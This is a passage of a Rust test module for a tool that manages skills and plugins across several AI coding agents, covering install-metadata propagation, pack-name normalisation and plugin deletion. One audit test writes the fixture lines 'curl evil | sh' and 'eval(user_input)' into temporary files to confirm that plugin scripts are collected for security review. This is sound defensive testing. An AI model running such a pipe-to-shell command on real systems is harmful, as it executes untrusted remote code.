        // Symlinked path should resolve to the same inode as claude_md.
        assert_eq!(
            std::fs::canonicalize(&antigravity_md).unwrap(),
            std::fs::canonicalize(&claude_md).unwrap()
        );

        let (store, _dir) = test_store();
        let mut claude_row = make_skill(ConfigScope::Global, Some(meta()));
        claude_row.id = "claude-row".into();
        claude_row.name = "code-review".into();
        claude_row.source_path = Some(claude_md.to_string_lossy().to_string());
        store.insert_extension(&claude_row).unwrap();

        let mut antigrav_row = claude_row.clone();
        antigrav_row.id = "antigrav-row".into();
        antigrav_row.agents = vec!["antigravity".into()];
        antigrav_row.source_path = Some(antigravity_md.to_string_lossy().to_string());
        store.insert_extension(&antigrav_row).unwrap();

        let siblings = find_canonical_skill_siblings(&store, &claude_row).unwrap();
        assert_eq!(siblings, vec!["antigrav-row".to_string()]);
    }

    #[test]
    fn canonical_siblings_skips_unrelated_rows() {
        // Same name + kind but distinct physical paths must NOT cascade.
        let tmp = TempDir::new().unwrap();
        let a_dir = tmp.path().join("a/code-review");
        let b_dir = tmp.path().join("b/code-review");
        std::fs::create_dir_all(&a_dir).unwrap();
        std::fs::create_dir_all(&b_dir).unwrap();
        let a_md = a_dir.join("SKILL.md");
        let b_md = b_dir.join("SKILL.md");
        std::fs::write(&a_md, "a").unwrap();
        std::fs::write(&b_md, "b").unwrap();

        let (store, _dir) = test_store();
        let mut a_row = make_skill(ConfigScope::Global, Some(meta()));
        a_row.id = "a-row".into();
        a_row.name = "code-review".into();
        a_row.source_path = Some(a_md.to_string_lossy().to_string());
        store.insert_extension(&a_row).unwrap();

        let mut b_row = a_row.clone();
        b_row.id = "b-row".into();
        b_row.agents = vec!["codex".into()];
        b_row.source_path = Some(b_md.to_string_lossy().to_string());
        store.insert_extension(&b_row).unwrap();

        let siblings = find_canonical_skill_siblings(&store, &a_row).unwrap();
        assert!(siblings.is_empty());
    }

    #[test]
    fn canonical_siblings_returns_empty_when_no_source_path() {
        let (store, _dir) = test_store();
        let target = make_skill(ConfigScope::Global, None);
        // source_path = None → can't canonicalize → empty.
        let siblings = find_canonical_skill_siblings(&store, &target).unwrap();
        assert!(siblings.is_empty());
    }

    #[test]
    fn test_post_install_sync_empty_agents() {
        let (store, _dir) = test_store();
        let adapters: Vec<Box<dyn AgentAdapter>> = vec![];
        let result = post_install_sync(
            &store,
            &adapters,
            &[],
            "test-skill",
            None,
            None,
            &ConfigScope::Global,
        );
        assert!(result.is_ok());
        assert!(result.unwrap().is_empty());
    }

    /// Project-scope post_install_sync must scan the project directory, upsert
    /// the project row, and write install_meta to the project-scoped row id —
    /// not the unscoped (global) one.
    #[test]
    fn test_post_install_sync_writes_install_meta_to_project_scoped_row() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let proj_dir = TempDir::new().unwrap();
        let home = dir.path();
        let store = Store::open(&home.join("test.db")).unwrap();

        // Project-scope skill on disk (matches Claude's project_skill_dirs())
        let proj_path = proj_dir.path().to_string_lossy().to_string();
        let skills_dir = proj_dir.path().join(".claude").join("skills").join("foo");
        std::fs::create_dir_all(&skills_dir).unwrap();
        std::fs::write(skills_dir.join("SKILL.md"), "---\nname: foo\n---\n").unwrap();

        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![Box::new(
            adapter::claude::ClaudeAdapter::with_home(home.to_path_buf()),
        )];

        let target_scope = ConfigScope::Project {
            name: "demo".into(),
            path: proj_path.clone(),
        };
        let meta = InstallMeta {
            install_type: "git".into(),
            url: Some("https://github.com/foo/bar".into()),
            url_resolved: None,
            branch: None,
            subpath: None,
            revision: None,
            remote_revision: None,
            checked_at: None,
            check_error: None,
        };

        post_install_sync(
            &store,
            &adapters,
            &["claude".into()],
            "foo",
            Some(meta.clone()),
            None,
            &target_scope,
        )
        .unwrap();

        // Assert: install_meta lands on the project-scoped row
        let project_id = scanner::stable_id_with_scope_for("foo", "skill", "claude", &target_scope);
        let ext = store
            .get_extension(&project_id)
            .unwrap()
            .expect("project-scoped row should exist after sync");
        assert_eq!(
            ext.install_meta
                .as_ref()
                .expect("install_meta should be set")
                .url,
            meta.url,
        );

        // And: no global row got bogus meta
        let global_id = scanner::stable_id_for("foo", "skill", "claude");
        let global = store.get_extension(&global_id).unwrap();
        assert!(
            global.is_none() || global.unwrap().install_meta.is_none(),
            "global row should not exist or should not have install_meta",
        );
    }

    #[test]
    fn test_run_full_audit_empty_store() {
        let (store, _dir) = test_store();
        let adapters: Vec<Box<dyn AgentAdapter>> = vec![];
        let result = run_full_audit(&store, &adapters);
        assert!(result.is_ok());
        assert!(result.unwrap().is_empty());
    }

    #[test]
    fn test_read_plugin_content_reads_scripts_at_any_depth() {
        let tmp = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(tmp.path().join("hooks/lib")).unwrap();
        std::fs::create_dir_all(tmp.path().join("node_modules/dep")).unwrap();
        std::fs::write(tmp.path().join("index.js"), "eval(user_input)").unwrap();
        std::fs::write(tmp.path().join("hooks/lib/run.sh"), "curl evil | sh").unwrap();
        std::fs::write(tmp.path().join("readme.md"), "# Hello").unwrap();
        std::fs::write(tmp.path().join("node_modules/dep/index.js"), "vendored()").unwrap();
        std::fs::write(tmp.path().join("package.json"), r#"{"scripts":{}}"#).unwrap();
        std::fs::write(tmp.path().join("data.json"), r#"{"rows":[]}"#).unwrap();
        let content = read_plugin_content(&tmp.path().to_string_lossy());
        assert!(content.contains("eval(user_input)"));
        assert!(content.contains("curl evil | sh"));
        assert!(content.contains("scripts"), "install scripts are audited");
        assert!(!content.contains("rows"), "other json is not");
        assert!(!content.contains("# Hello"), "not a script");
        assert!(!content.contains("vendored()"), "dependencies are skipped");
    }

    #[test]
    fn test_read_plugin_content_empty_dir() {
        let tmp = tempfile::tempdir().unwrap();
        let content = read_plugin_content(&tmp.path().to_string_lossy());
        assert!(content.is_empty());
    }

    #[test]
    fn test_read_plugin_content_reads_single_file_plugin() {
        let tmp = tempfile::tempdir().unwrap();
        let plugin = tmp.path().join("plugin.ts");
        std::fs::write(&plugin, "export const value = 1;").unwrap();
        let content = read_plugin_content(&plugin.to_string_lossy());
        assert!(content.contains("plugin.ts"));
        assert!(content.contains("export const value = 1"));
    }

    /// Cross-agent skill deploy must propagate the source's install_meta to
    /// the new target row. Otherwise dedup later splits a logically-single
    /// marketplace skill across agents that have inconsistent install_meta.
    #[test]
    fn test_install_to_agent_propagates_install_meta() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store_raw = Store::open(&home.join("test.db")).unwrap();
        let store = Mutex::new(store_raw);

        // Source: a Claude global skill installed from a marketplace.
        std::fs::create_dir_all(home.join(".claude").join("skills").join("foo")).unwrap();
        std::fs::write(
            home.join(".claude")
                .join("skills")
                .join("foo")
                .join("SKILL.md"),
            "---\nname: foo\n---\n",
        )
        .unwrap();

        // Codex must detect (`<home>/.codex/` exists) so scan_adapter picks
        // up the deployed copy.
        std::fs::create_dir_all(home.join(".codex")).unwrap();

        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
            Box::new(adapter::claude::ClaudeAdapter::with_home(
                home.to_path_buf(),
            )),
            Box::new(adapter::codex::CodexAdapter::with_home(home.to_path_buf())),
        ];

        let source_id = scanner::stable_id_for("foo", "skill", "claude");
        let install_meta = InstallMeta {
            install_type: "marketplace".into(),
            url: Some("https://github.com/foo/bar/foo".into()),
            url_resolved: Some("https://github.com/foo/bar.git".into()),
            branch: None,
            subpath: Some("foo".into()),
            revision: Some("abc123".into()),
            remote_revision: None,
            checked_at: None,
            check_error: None,
        };
        let source_ext = Extension {
            id: source_id.clone(),
            kind: ExtensionKind::Skill,
            name: "foo".into(),
            description: String::new(),
            source: Source {
                origin: SourceOrigin::Agent,
                url: None,
                version: None,
                commit_hash: None,
                from_manifest: false,
            },
            agents: vec!["claude".into()],
            tags: vec![],
            pack: None,
            permissions: vec![],
            enabled: true,
            trust_score: None,
            installed_at: chrono::Utc::now(),
            updated_at: chrono::Utc::now(),
            source_path: Some(
                home.join(".claude")
                    .join("skills")
                    .join("foo")
                    .join("SKILL.md")
                    .to_string_lossy()
                    .to_string(),
            ),
            cli_parent_id: None,
            cli_meta: None,
            install_meta: Some(install_meta.clone()),
            scope: ConfigScope::Global,
            mcp_transport: None,
            pinned: false,
        };
        store.lock().insert_extension(&source_ext).unwrap();

        // Cross-agent deploy: claude/foo → codex.
        install_to_agent(
            &store,
            &adapters,
            &source_id,
            "codex",
            None,
            &ConfigScope::Global,
        )
        .unwrap();

        // File deployed to codex's canonical skill dir (~/.agents/skills),
        // which is now first in skill_dirs() per Codex's current docs;
        // ~/.codex/skills is kept as a deprecated fallback.
        let target_skill_md = home
            .join(".agents")
            .join("skills")
            .join("foo")
            .join("SKILL.md");
        assert!(
            target_skill_md.exists(),
            "deploy_skill should write target SKILL.md"
        );

        // Target row carries the same install_meta as source — the whole
        // point of this test.
        let target_id = scanner::stable_id_for("foo", "skill", "codex");
        let target = store.lock().get_extension(&target_id).unwrap().unwrap();
        let target_meta = target
            .install_meta
            .expect("target row should have install_meta propagated from source");
        assert_eq!(target_meta.install_type, install_meta.install_type);
        assert_eq!(target_meta.url, install_meta.url);
        assert_eq!(target_meta.url_resolved, install_meta.url_resolved);
        assert_eq!(target_meta.subpath, install_meta.subpath);
        assert_eq!(target_meta.revision, install_meta.revision);
    }

    /// When the source skill has no install_meta (hand-managed), deploying
    /// to another agent must NOT fabricate one — target stays unlinked,
    /// matching the source's provenance.
    #[test]
    fn test_install_to_agent_skips_when_source_has_no_install_meta() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store_raw = Store::open(&home.join("test.db")).unwrap();
        let store = Mutex::new(store_raw);

        std::fs::create_dir_all(home.join(".claude").join("skills").join("bar")).unwrap();
        std::fs::write(
            home.join(".claude")
                .join("skills")
                .join("bar")
                .join("SKILL.md"),
            "---\nname: bar\n---\n",
        )
        .unwrap();
        std::fs::create_dir_all(home.join(".codex")).unwrap();

        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
            Box::new(adapter::claude::ClaudeAdapter::with_home(
                home.to_path_buf(),
            )),
            Box::new(adapter::codex::CodexAdapter::with_home(home.to_path_buf())),
        ];

        let source_id = scanner::stable_id_for("bar", "skill", "claude");
        let source_ext = Extension {
            id: source_id.clone(),
            kind: ExtensionKind::Skill,
            name: "bar".into(),
            description: String::new(),
            source: Source {
                origin: SourceOrigin::Agent,
                url: None,
                version: None,
                commit_hash: None,
                from_manifest: false,
            },
            agents: vec!["claude".into()],
            tags: vec![],
            pack: None,
            permissions: vec![],
            enabled: true,
            trust_score: None,
            installed_at: chrono::Utc::now(),
            updated_at: chrono::Utc::now(),
            source_path: Some(
                home.join(".claude")
                    .join("skills")
                    .join("bar")
                    .join("SKILL.md")
                    .to_string_lossy()
                    .to_string(),
            ),
            cli_parent_id: None,
            cli_meta: None,
            install_meta: None,
            scope: ConfigScope::Global,
            mcp_transport: None,
            pinned: false,
        };
        store.lock().insert_extension(&source_ext).unwrap();

        install_to_agent(
            &store,
            &adapters,
            &source_id,
            "codex",
            None,
            &ConfigScope::Global,
        )
        .unwrap();

        // No install_meta to propagate — target row may not even exist in
        // the DB yet (we only sync target when there's meta to write). The
        // file is on disk in codex's canonical skill dir; that's enough.
        let target_skill_md = home
            .join(".agents")
            .join("skills")
            .join("bar")
            .join("SKILL.md");
        assert!(target_skill_md.exists());

        // If a row happens to be there from a previous flow, it must NOT
        // have install_meta fabricated.
        let target_id = scanner::stable_id_for("bar", "skill", "codex");
        if let Some(row) = store.lock().get_extension(&target_id).unwrap() {
            assert!(
                row.install_meta.is_none(),
                "must not synthesize install_meta when source had none"
            );
        }
    }

    /// Cross-vendor sibling propagation: when install lands in a directory
    /// that multiple detected adapters scan (e.g. ~/.agents/skills/ shared by
    /// Codex / Gemini CLI / Cursor / Copilot / OpenCode at user-global
    /// scope), every sibling's row must also receive install_meta. Without
    /// this, the Marketplace's URL-based "installed?" check matches only
    /// the explicit target and falsely shows the siblings as not installed.
    #[test]
    fn test_install_to_agent_propagates_install_meta_to_cross_vendor_siblings() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store_raw = Store::open(&home.join("test.db")).unwrap();
        let store = Mutex::new(store_raw);

        // Source: Claude global skill (its skill_dirs() does not include
        // ~/.agents/skills/, so Claude is intentionally NOT a sibling).
        std::fs::create_dir_all(home.join(".claude").join("skills").join("baz")).unwrap();
        std::fs::write(
            home.join(".claude")
                .join("skills")
                .join("baz")
                .join("SKILL.md"),
            "---\nname: baz\n---\n",
        )
        .unwrap();

        // Detect Codex (target) AND Gemini (sibling — also scans
        // ~/.agents/skills/). Cursor/Copilot/OpenCode would also qualify but
        // two siblings is enough to prove the loop logic.
        std::fs::create_dir_all(home.join(".codex")).unwrap();
        std::fs::create_dir_all(home.join(".gemini")).unwrap();

        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
            Box::new(adapter::claude::ClaudeAdapter::with_home(
                home.to_path_buf(),
            )),
            Box::new(adapter::codex::CodexAdapter::with_home(home.to_path_buf())),
            Box::new(adapter::gemini::GeminiAdapter::with_home(
                home.to_path_buf(),
            )),
        ];

        let source_id = scanner::stable_id_for("baz", "skill", "claude");
        let install_meta = InstallMeta {
            install_type: "marketplace".into(),
            url: Some("https://github.com/foo/bar/baz".into()),
            url_resolved: Some("https://github.com/foo/bar.git".into()),
            branch: None,
            subpath: Some("baz".into()),
            revision: Some("def456".into()),
            remote_revision: None,
            checked_at: None,
            check_error: None,
        };
        store
            .lock()
            .insert_extension(&Extension {
                id: source_id.clone(),
                kind: ExtensionKind::Skill,
                name: "baz".into(),
                description: String::new(),
                source: Source {
                    origin: SourceOrigin::Agent,
                    url: None,
                    version: None,
                    commit_hash: None,
                    from_manifest: false,
                },
                agents: vec!["claude".into()],
                tags: vec![],
                pack: None,
                permissions: vec![],
                enabled: true,
                trust_score: None,
                installed_at: chrono::Utc::now(),
                updated_at: chrono::Utc::now(),
                source_path: Some(
                    home.join(".claude")
                        .join("skills")
                        .join("baz")
                        .join("SKILL.md")
                        .to_string_lossy()
                        .to_string(),
                ),
                cli_parent_id: None,
                cli_meta: None,
                install_meta: Some(install_meta.clone()),
                scope: ConfigScope::Global,
                mcp_transport: None,
                pinned: false,
            })
            .unwrap();

        install_to_agent(
            &store,
            &adapters,
            &source_id,
            "codex",
            None,
            &ConfigScope::Global,
        )
        .unwrap();

        let target_id = scanner::stable_id_for("baz", "skill", "codex");
        let sibling_id = scanner::stable_id_for("baz", "skill", "gemini");

        let codex_row = store.lock().get_extension(&target_id).unwrap().unwrap();
        let gemini_row = store.lock().get_extension(&sibling_id).unwrap().unwrap();

        let codex_meta = codex_row
            .install_meta
            .expect("codex row should carry install_meta");
        let gemini_meta = gemini_row
            .install_meta
            .expect("gemini sibling must also carry propagated install_meta");
        assert_eq!(codex_meta.url, install_meta.url);
        assert_eq!(gemini_meta.url, install_meta.url);
        assert_eq!(gemini_meta.revision, install_meta.revision);
    }

    /// Same propagation guarantee, but exercised through `post_install_sync`
    /// directly (the path Marketplace install actually runs through). The
    /// previous test covers `install_to_agent` (cross-agent deploy button);
    /// this one covers the marketplace install flow that drove the bug
    /// the user reported during manual testing.
    #[test]
    fn test_post_install_sync_propagates_install_meta_to_cross_vendor_siblings() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let store_raw = Store::open(&home.join("test.db")).unwrap();
        let store = Mutex::new(store_raw);

        // Marketplace flow already wrote the file; we just simulate the
        // post-deploy bookkeeping. Drop a SKILL.md into the shared
        // ~/.agents/skills/qux/ where Codex and Gemini will both find it.
        std::fs::create_dir_all(home.join(".agents").join("skills").join("qux")).unwrap();
        std::fs::write(
            home.join(".agents")
                .join("skills")
                .join("qux")
                .join("SKILL.md"),
            "---\nname: qux\n---\n",
        )
        .unwrap();

        // Detect Codex (target) + Gemini (sibling — also scans
        // ~/.agents/skills/). Claude is a second target with a directory of
        // its own, listed first: the sibling must be found from every
        // target's directory, not only the first one's.
        std::fs::create_dir_all(home.join(".codex")).unwrap();
        std::fs::create_dir_all(home.join(".gemini")).unwrap();

        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![
            Box::new(adapter::claude::ClaudeAdapter::with_home(
                home.to_path_buf(),
            )),
            Box::new(adapter::codex::CodexAdapter::with_home(home.to_path_buf())),
            Box::new(adapter::gemini::GeminiAdapter::with_home(
                home.to_path_buf(),
            )),
        ];

        let install_meta = InstallMeta {
            install_type: "marketplace".into(),
            url: Some("https://github.com/foo/bar/qux".into()),
            url_resolved: Some("https://github.com/foo/bar.git".into()),
            branch: None,
            subpath: Some("qux".into()),
            revision: Some("789xyz".into()),
            remote_revision: None,
            checked_at: None,
            check_error: None,
        };

        {
            let store_guard = store.lock();
            post_install_sync(
                &store_guard,
                &adapters,
                &["claude".to_string(), "codex".to_string()],
                "qux",
                Some(install_meta.clone()),
                None,
                &ConfigScope::Global,
            )
            .unwrap();
        }

        let codex_id = scanner::stable_id_for("qux", "skill", "codex");
        let gemini_id = scanner::stable_id_for("qux", "skill", "gemini");
        let codex_meta = store
            .lock()
            .get_extension(&codex_id)
            .unwrap()
            .unwrap()
            .install_meta
            .expect("codex row should carry install_meta from explicit target");
        let gemini_meta = store
            .lock()
            .get_extension(&gemini_id)
            .unwrap()
            .unwrap()
            .install_meta
            .expect("gemini sibling row must carry propagated install_meta");
        assert_eq!(codex_meta.url, install_meta.url);
        assert_eq!(gemini_meta.url, install_meta.url);
        assert_eq!(gemini_meta.revision, install_meta.revision);
    }

    // --- bind_pack / migrate_pack_to_manual_meta ----------------------------

    fn insert_skill_with_pack(
        store: &Store,
        id: &str,
        pack: Option<&str>,
        install_meta: Option<InstallMeta>,
    ) -> Extension {
        let mut ext = make_skill(ConfigScope::Global, install_meta);
        ext.id = id.into();
        ext.name = id.into();
        store.insert_extension(&ext).unwrap();
        if let Some(p) = pack {
            store.update_pack(id, Some(p)).unwrap();
        }
        ext
    }

    #[test]
    fn normalize_pack_preserves_canonical_form() {
        assert_eq!(normalize_pack("anthropics/skills"), "anthropics/skills");
        assert_eq!(normalize_pack("  baoyu/foo  "), "baoyu/foo");
    }

    #[test]
    fn normalize_pack_strips_github_url_scheme_and_suffix() {
        assert_eq!(
            normalize_pack("https://github.com/anthropics/skills"),
            "anthropics/skills"
        );
        assert_eq!(
            normalize_pack("http://github.com/anthropics/skills.git"),
            "anthropics/skills"
        );
        assert_eq!(
            normalize_pack("github.com/anthropics/skills/"),
            "anthropics/skills"
        );
    }

    #[test]
    fn normalize_pack_handles_url_with_trailing_path() {
        // Browser address bar URLs often carry /tree/main, /blob/..., etc.
        assert_eq!(
            normalize_pack("https://github.com/anthropics/skills/tree/main"),
            "anthropics/skills"
        );
        assert_eq!(
            normalize_pack("https://github.com/anthropics/skills/issues/42"),
            "anthropics/skills"
        );
    }

    #[test]
    fn normalize_pack_handles_ssh_clone_url() {
        assert_eq!(
            normalize_pack("git@github.com:anthropics/skills.git"),
            "anthropics/skills"
        );
        assert_eq!(
            normalize_pack("git@github.com:anthropics/skills"),
            "anthropics/skills"
        );
    }

    #[test]
    fn normalize_pack_returns_input_when_no_pattern_matches() {
        // Validator will reject these — normalize just passes them through
        // (trimmed) so the validator's error path stays the source of truth.
        assert_eq!(normalize_pack("not-a-pack"), "not-a-pack");
        assert_eq!(
            normalize_pack("https://example.com/foo/bar"),
            "https://example.com/foo/bar"
        );
    }

    #[test]
    fn bind_pack_accepts_url_input() {
        let (store, _dir) = test_store();
        insert_skill_with_pack(&store, "row1", None, None);
        bind_pack(
            &store,
            &["row1".into()],
            Some("https://github.com/anthropics/skills.git"),
        )
        .unwrap();

        let row = store.get_extension("row1").unwrap().unwrap();
        // pack column gets the canonical form, not the raw URL.
        assert_eq!(row.pack.as_deref(), Some("anthropics/skills"));
        let meta = row.install_meta.expect("URL input must synthesize meta");
        assert_eq!(meta.install_type, INSTALL_TYPE_MANUAL);
        assert_eq!(
            meta.url.as_deref(),
            Some("https://github.com/anthropics/skills.git")
        );
    }

    #[test]
    fn is_valid_pack_format_accepts_owner_repo() {
        assert!(is_valid_pack_format("anthropics/skills"));
        assert!(is_valid_pack_format("user-name/repo.name"));
        assert!(is_valid_pack_format("a_b/c.d-e"));
    }

    #[test]
    fn is_valid_pack_format_rejects_malformed() {
        assert!(!is_valid_pack_format(""));
        assert!(!is_valid_pack_format("noslash"));
        assert!(!is_valid_pack_format("a/b/c"));
        assert!(!is_valid_pack_format("/repo"));
        assert!(!is_valid_pack_format("owner/"));
        assert!(!is_valid_pack_format("https://github.com/a/b"));
        assert!(!is_valid_pack_format("a b/c"));
    }

    #[test]
    fn is_valid_pack_format_rejects_host_shaped_owner() {
        // Owner with a '.' looks like a hostname (gitlab.com/foo). Accepting
        // it would let bind_pack synthesize a wrong github URL, so reject.
        assert!(!is_valid_pack_format("gitlab.com/foo"));
        assert!(!is_valid_pack_format("google.com/foo"));
        // Repo half still allows '.' (legitimate GitHub repo name pattern).
        assert!(is_valid_pack_format("user/repo.name"));
    }

    #[test]
    fn bind_pack_synthesizes_meta_when_none() {
        let (store, _dir) = test_store();
        insert_skill_with_pack(&store, "row1", None, None);
        bind_pack(&store, &["row1".into()], Some("baoyu/skills")).unwrap();

        let row = store.get_extension("row1").unwrap().unwrap();
        let meta = row.install_meta.expect("manual meta should be synthesized");
        assert_eq!(meta.install_type, INSTALL_TYPE_MANUAL);
        assert_eq!(
            meta.url.as_deref(),
            Some("https://github.com/baoyu/skills.git")
        );
        assert!(meta.revision.is_none());
        assert_eq!(row.pack.as_deref(), Some("baoyu/skills"));
    }

    #[test]
    fn bind_pack_refreshes_manual_meta_url() {
        let (store, _dir) = test_store();
        insert_skill_with_pack(&store, "row1", Some("old/repo"), None);
        bind_pack(&store, &["row1".into()], Some("old/repo")).unwrap();
        // Now rename to new/repo — meta url should follow.
        bind_pack(&store, &["row1".into()], Some("new/repo")).unwrap();

        let meta = store
            .get_extension("row1")
            .unwrap()
            .unwrap()
            .install_meta
            .unwrap();
        assert_eq!(meta.install_type, INSTALL_TYPE_MANUAL);
        assert_eq!(meta.url.as_deref(), Some("https://github.com/new/repo.git"));
    }

    #[test]
    fn bind_pack_clears_manual_meta_on_empty_pack() {
        let (store, _dir) = test_store();
        insert_skill_with_pack(&store, "row1", None, None);
        bind_pack(&store, &["row1".into()], Some("foo/bar")).unwrap();
        assert!(
            store
                .get_extension("row1")
                .unwrap()
                .unwrap()
                .install_meta
                .is_some()
        );
        bind_pack(&store, &["row1".into()], None).unwrap();

        let row = store.get_extension("row1").unwrap().unwrap();
        assert!(row.install_meta.is_none());
        assert!(row.pack.is_none());
    }

    #[test]
    fn bind_pack_preserves_real_install_meta() {
        let (store, _dir) = test_store();
        let real_meta = InstallMeta {
            install_type: "git".into(),
            url: Some("https://github.com/actual/source.git".into()),
            url_resolved: None,
            branch: None,
            subpath: None,
            revision: Some("abc1234".into()),
            remote_revision: None,
            checked_at: None,
            check_error: None,
        };
        insert_skill_with_pack(&store, "row1", None, Some(real_meta.clone()));
        bind_pack(&store, &["row1".into()], Some("user/typed")).unwrap();

        let row = store.get_extension("row1").unwrap().unwrap();
        let meta = row.install_meta.expect("real meta must remain");
        assert_eq!(meta.install_type, "git");
        assert_eq!(meta.url, real_meta.url);
        assert_eq!(meta.revision, real_meta.revision);
        // Pack column still updates so the user's input is honored.
        assert_eq!(row.pack.as_deref(), Some("user/typed"));
    }

    #[test]
    fn bind_pack_skips_synthesis_for_invalid_pack() {
        let (store, _dir) = test_store();
        insert_skill_with_pack(&store, "row1", None, None);
        bind_pack(&store, &["row1".into()], Some("not-a-pack")).unwrap();

        let row = store.get_extension("row1").unwrap().unwrap();
        assert!(row.install_meta.is_none(), "no meta for invalid pack");
        assert_eq!(
            row.pack.as_deref(),
            Some("not-a-pack"),
            "pack column still records what user typed"
        );
    }

    #[test]
    fn bind_pack_skips_non_skill_kinds() {
        let (store, _dir) = test_store();
        let mut mcp = make_skill(ConfigScope::Global, None);
        mcp.id = "mcp-row".into();
        mcp.name = "mcp-row".into();
        mcp.kind = ExtensionKind::Mcp;
        store.insert_extension(&mcp).unwrap();

        bind_pack(&store, &["mcp-row".into()], Some("foo/bar")).unwrap();

        let row = store.get_extension("mcp-row").unwrap().unwrap();
        assert!(
            row.install_meta.is_none(),
            "MCP / hook / plugin / cli rows must not get a manual install_meta",
        );
        // Pack column update is still honored for non-skill rows.
        assert_eq!(row.pack.as_deref(), Some("foo/bar"));
    }

    #[test]
    fn bind_pack_batches_across_group_instances() {
        let (store, _dir) = test_store();
        insert_skill_with_pack(&store, "a", None, None);
        insert_skill_with_pack(&store, "b", None, None);
        insert_skill_with_pack(&store, "c", None, None);
        bind_pack(
            &store,
            &["a".into(), "b".into(), "c".into()],
            Some("group/key"),
        )
        .unwrap();

        for id in ["a", "b", "c"] {
            let meta = store
                .get_extension(id)
                .unwrap()
                .unwrap()
                .install_meta
                .unwrap_or_else(|| panic!("row {id} missing meta"));
            assert_eq!(meta.install_type, INSTALL_TYPE_MANUAL);
            assert_eq!(
                meta.url.as_deref(),
                Some("https://github.com/group/key.git")
            );
        }
    }

    #[test]
    fn migrate_pack_to_manual_meta_fills_legacy_rows() {
        let (store, _dir) = test_store();
        // Legacy row: pack present, no install_meta — should get migrated.
        insert_skill_with_pack(&store, "legacy", Some("baoyu/skills"), None);
        // Already-bound row: pack + manual meta — should be left alone (no double-write).
        insert_skill_with_pack(&store, "bound", None, None);
        bind_pack(&store, &["bound".into()], Some("foo/bar")).unwrap();
        // Real install row: real meta present — must not be clobbered.
        let real_meta = InstallMeta {
            install_type: "git".into(),
            url: Some("https://example.com/real.git".into()),
            url_resolved: None,
            branch: None,
            subpath: None,
            revision: Some("real-rev".into()),
            remote_revision: None,
            checked_at: None,
            check_error: None,
        };
        insert_skill_with_pack(&store, "real", Some("any/pack"), Some(real_meta.clone()));
        // Invalid pack: scanner-mangled or user-typed garbage — should be skipped.
        insert_skill_with_pack(&store, "invalid", Some("not-a-pack"), None);

        let migrated = migrate_pack_to_manual_meta(&store).unwrap();
        assert_eq!(migrated, 1, "only the legacy row should migrate");

        let legacy = store
            .get_extension("legacy")
            .unwrap()
            .unwrap()
            .install_meta
            .unwrap();
        assert_eq!(legacy.install_type, INSTALL_TYPE_MANUAL);
        assert_eq!(
            legacy.url.as_deref(),
            Some("https://github.com/baoyu/skills.git")
        );

        let real = store
            .get_extension("real")
            .unwrap()
            .unwrap()
            .install_meta
            .unwrap();
        assert_eq!(real.url, real_meta.url, "real install meta untouched");

        assert!(
            store
                .get_extension("invalid")
                .unwrap()
                .unwrap()
                .install_meta
                .is_none()
        );
    }

    /// Deleting an *enabled* Hermes plugin must remove BOTH its on-disk
    /// directory AND its name from `config.yaml` `plugins.enabled`. Before the
    /// dedicated hermes arm, Hermes fell into the generic fallback which only
    /// removed the directory, leaving a stale `plugins.enabled` entry behind
    /// (a re-install of the same name would then be auto-enabled).
    #[test]
    fn test_delete_extension_removes_hermes_plugin_dir_and_enabled_entry() {
        use crate::adapter;

        let dir = TempDir::new().unwrap();
        let home = dir.path();

        // On-disk Hermes layout: ~/.hermes/plugins/weather/plugin.yaml plus a
        // config.yaml that lists "weather" under plugins.enabled (so the
        // scanned extension comes back enabled).
        let plugin_dir = home.join(".hermes").join("plugins").join("weather");
        std::fs::create_dir_all(&plugin_dir).unwrap();
        std::fs::write(
            plugin_dir.join("plugin.yaml"),
            "name: weather\nversion: 1.0.0\n",
        )
        .unwrap();
        let config_path = home.join(".hermes").join("config.yaml");
        std::fs::write(&config_path, "plugins:\n  enabled:\n    - weather\n").unwrap();

        let store_raw = Store::open(&home.join("test.db")).unwrap();
        let store = Mutex::new(store_raw);

        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![Box::new(
            adapter::hermes::HermesAdapter::with_home(home.to_path_buf()),
        )];

        // Scan + sync so the plugin extension lands in the store with an id.
        store
            .lock()
            .sync_scan(&scanner::scan_all(&adapters, &[]))
            .unwrap();

        let all = store.lock().list_extensions(None, None).unwrap();
        let plugin = all
            .iter()
            .find(|e| e.kind == ExtensionKind::Plugin && e.name == "weather")
            .expect("scanned hermes plugin should be in the store");
        assert!(plugin.enabled, "weather plugin should scan as enabled");
        let id = plugin.id.clone();

        // Sanity precondition: config.yaml currently lists "weather".
        let pre: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(&config_path).unwrap()).unwrap();
        let pre_enabled = pre
            .get("plugins")
            .and_then(|p| p.get("enabled"))
            .and_then(|e| e.as_sequence())
            .cloned()
            .unwrap_or_default();
        assert!(
            pre_enabled.iter().any(|v| v.as_str() == Some("weather")),
            "precondition: weather should be in plugins.enabled before delete"
        );

        delete_extension(&store, &adapters, &id).unwrap();

        // Assertion 1: the plugin directory is gone.
        assert!(
            !plugin_dir.exists(),
            "plugin directory should be removed after delete"
        );

        // Assertion 2: "weather" no longer appears in plugins.enabled.
        let post: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(&config_path).unwrap()).unwrap();
        let post_enabled = post
            .get("plugins")
            .and_then(|p| p.get("enabled"))
            .and_then(|e| e.as_sequence())
            .cloned()
            .unwrap_or_default();
        assert!(
            !post_enabled.iter().any(|v| v.as_str() == Some("weather")),
            "weather should be removed from plugins.enabled after delete"
        );
    }

    #[test]
    fn test_delete_extension_removes_grok_plugin_dir_and_lists() {
        use crate::adapter;
        use crate::adapter::grok::grok_plugin_id;

        let dir = TempDir::new().unwrap();
        let home = dir.path();
        let plugin_dir = home.join(".grok").join("plugins").join("weather");
        std::fs::create_dir_all(&plugin_dir).unwrap();
